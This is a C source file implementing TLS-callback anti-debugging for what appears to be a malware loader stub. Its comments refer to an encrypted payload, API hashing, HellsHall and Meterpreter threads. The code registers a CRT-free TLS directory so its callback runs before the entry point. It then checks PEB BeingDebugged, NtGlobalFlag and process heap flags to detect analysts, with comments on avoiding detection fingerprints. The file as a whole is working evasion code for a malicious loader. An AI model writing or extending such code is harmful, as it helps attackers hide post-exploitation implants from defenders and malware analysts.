/*
 * TlsCallback.c  —  Anti-debug / anti-analysis TLS callbacks
 *
 * TLS (Thread Local Storage) callbacks are registered in the .tls PE section
 * and are invoked by the Windows Loader BEFORE AddressOfEntryPoint receives
 * control.  This means:
 *   - ApiHashing_InitHashes() has NOT been called yet.
 *   - The v2 AEAD key has NOT been derived; no payload is in memory.
 *   - ntdll and kernel32 ARE mapped; the process heap IS initialised.
 *
 * As a consequence, the only safe primitives available here are:
 *   - CPU intrinsics  (__readgsqword / __readfsdword)
 *   - Direct PEB/heap field reads via pointer arithmetic
 *   - No CRT, no ApiHashing, no HellsHall — zero external dependencies
 *
 * A positive check therefore only publishes g_TlsDebugDetected; terminating
 * the process from here would require an API call, and no API is resolved yet.
 * The loader reads the flag after EntryPoint takes over and decides what to do.
 *
 * =========================================================================
 * Registration
 *
 *   AddressOfCallBacks points at an explicit NULL-terminated array of
 *   PIMAGE_TLS_CALLBACK in .rdata — no .CRT$XL? sentinels involved.
 *
 *   Do NOT reintroduce the .CRT$XLA / .CRT$XLB / .CRT$XLZ convention: the
 *   start/end sentinels must be read-only while the callback slot needs
 *   read/write, so the linker splits them into TWO .CRT sections instead of
 *   one contiguous block.  `&__xl_a + 1` then points at the XLZ sentinel
 *   (NULL), the table reads as empty to the loader, the callback never runs,
 *   and the output carries a duplicate .CRT section.
 *
 *   /INCLUDE:_tls_used  — forces emission of IMAGE_DIRECTORY_ENTRY_TLS even
 *                         when there are no __declspec(thread) variables.
 *
 *   x64: decorated names are identical to C names (no leading underscore).
 *   x86: MSVC prepends '_', so _tls_used -> __tls_used; adjust if building x86.
 * =========================================================================
 */

#include <Windows.h>
#include "Structs.h"

/* Forward declaration so the table below can reference the callback */
void NTAPI TlsCallback_AntiDebug(PVOID DllHandle, DWORD dwReason, PVOID Reserved);

/* =========================================================================
 * CRT-free TLS infrastructure
 *
 * The MSVC CRT normally provides _tls_used (IMAGE_TLS_DIRECTORY) and the .tls
 * section sentinels.  Since this Stub links with /NODEFAULTLIB we supply them
 * ourselves.  There are no __declspec(thread) variables, so the .tls payload
 * is just the two boundary bytes; the loader still expects a valid range.
 * ========================================================================= */
#pragma section(".tls",     long, read, write)
#pragma section(".tls$ZZZ", long, read, write)
__declspec(allocate(".tls"))     char _tls_start = 0;
__declspec(allocate(".tls$ZZZ")) char _tls_end   = 0;

/* Loader writes the TLS slot index here at process attach */
static ULONG _tls_index = 0;

/* Callback table — explicit, NULL-terminated, single contiguous object.
 * The loader walks it until it hits the trailing NULL. */
static const PIMAGE_TLS_CALLBACK _tls_callbacks[] = {
    TlsCallback_AntiDebug,
    NULL
};

/* IMAGE_TLS_DIRECTORY — satisfies /INCLUDE:_tls_used without the CRT */
const IMAGE_TLS_DIRECTORY _tls_used = {
    (ULONG_PTR)&_tls_start,
    (ULONG_PTR)&_tls_end,
    (ULONG_PTR)&_tls_index,
    (ULONG_PTR)_tls_callbacks,
    0,                          /* SizeOfZeroFill */
    0                           /* Characteristics */
};

/* ---- linker directive: force emission of the TLS directory ------------- */
#pragma comment(linker, "/INCLUDE:_tls_used")

/* Published to the rest of the Stub: set by the callback, consumed by the
 * loader once APIs are resolved.  volatile — the write happens in a loader-
 * callback context the compiler must not cache or elide. */
volatile DWORD g_TlsDebugDetected = 0;

/* =========================================================================
 *  TlsCallback_AntiDebug
 *
 *  Runs on DLL_PROCESS_ATTACH only (i.e., once, at process startup).
 *  Thread attach/detach events are ignored — they fire for every Meterpreter
 *  channel thread and would add unnecessary overhead.
 *
 *  Checks performed:
 *
 *  [1] PEB->BeingDebugged
 *      Byte set by the kernel when any Win32 debugger (x64dbg, WinDbg,
 *      OllyDbg, Visual Studio) attaches.  IsDebuggerPresent() reads this
 *      same byte.  We read it directly to avoid importing that function
 *      and to resist API-level hooks that redirect IsDebuggerPresent.
 *
 *  [2] PEB->NtGlobalFlag & 0x70
 *      ntdll sets three heap instrumentation flags whenever a debugger is
 *      present during process creation:
 *        FLG_HEAP_ENABLE_TAIL_CHECK    0x10
 *        FLG_HEAP_ENABLE_FREE_CHECK    0x20
 *        FLG_HEAP_VALIDATE_PARAMETERS  0x40
 *      These persist for the lifetime of the process.  Offset is
 *      architecture-dependent (PEB layout differs between x86 and x64).
 *        x64: NtGlobalFlag at PEB + 0x0BC
 *        x86: NtGlobalFlag at PEB + 0x068
 *
 *  [3] ProcessHeap->Flags   != 2   (HEAP_GROWABLE only in a clean process)
 *  [4] ProcessHeap->ForceFlags != 0
 *      ntdll adds instrumentation bits to the default process heap when
 *      heap debug flags are active.  A clean process always has Flags == 2
 *      and ForceFlags == 0.
 *        x64: Flags at heap + 0x70,  ForceFlags at heap + 0x74
 *        x86: Flags at heap + 0x40,  ForceFlags at heap + 0x44
 *      In Structs.h the ProcessHeap pointer lives at PEB.Reserved4[1]
 *      (matches the public winternl.h layout).
 *
 *  On detection: g_TlsDebugDetected = 1
 *    - No intrinsic and no API call — both would be a fingerprint of their
 *      own (int 0x29 is heavily watched, imports are not resolvable here)
 *    - All four checks run unconditionally; the flag is a latch, not a
 *      branch, so the amount of work done is identical in both cases
 * ========================================================================= */
void NTAPI TlsCallback_AntiDebug(PVOID DllHandle, DWORD dwReason, PVOID Reserved)
{
    /* Only run environment checks at process startup */
    if (dwReason != DLL_PROCESS_ATTACH)
        return;

    /* Obtain PEB pointer via segment register — no API call required.
     * GS:[0x60] on x64, FS:[0x30] on x86 always points to the current PEB. */
#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif

    /* Paranoia guard — PEB is always valid at this point, but avoid a null
     * deref that would create a visible crash before the loader can react. */
    if (!pPeb)
        return;

    /* ------------------------------------------------------------------
     * Check 1: BeingDebugged (PEB + 0x002)
     * ------------------------------------------------------------------ */
    if (pPeb->BeingDebugged)
        g_TlsDebugDetected = 1;

    /* ------------------------------------------------------------------
     * Check 2: NtGlobalFlag — heap instrumentation bits set by ntdll
     *          when a debugger is present at process creation time
     * ------------------------------------------------------------------ */
#if defined(_M_X64)
    ULONG ntGlobalFlag = *(PULONG)((PBYTE)pPeb + 0xBC);
#else
    ULONG ntGlobalFlag = *(PULONG)((PBYTE)pPeb + 0x68);
#endif

    if (ntGlobalFlag & 0x70)
        g_TlsDebugDetected = 1;

    /* ------------------------------------------------------------------
     * Checks 3 & 4: Process heap flags
     *   PEB.Reserved4[1] == PEB.ProcessHeap in the public winternl.h layout
     * ------------------------------------------------------------------ */
    PVOID pHeap = pPeb->Reserved4[1];
    if (pHeap)
    {
#if defined(_M_X64)
        ULONG heapFlags      = *(PULONG)((PBYTE)pHeap + 0x70);
        ULONG heapForceFlags = *(PULONG)((PBYTE)pHeap + 0x74);
#else
        ULONG heapFlags      = *(PULONG)((PBYTE)pHeap + 0x40);
        ULONG heapForceFlags = *(PULONG)((PBYTE)pHeap + 0x44);
#endif
        /* Clean process: Flags == HEAP_GROWABLE (0x2), ForceFlags == 0.
         * Any extra bits or non-zero ForceFlags reveal a debug session. */
        if ((heapFlags & ~2UL) != 0 || heapForceFlags != 0)
            g_TlsDebugDetected = 1;
    }
}
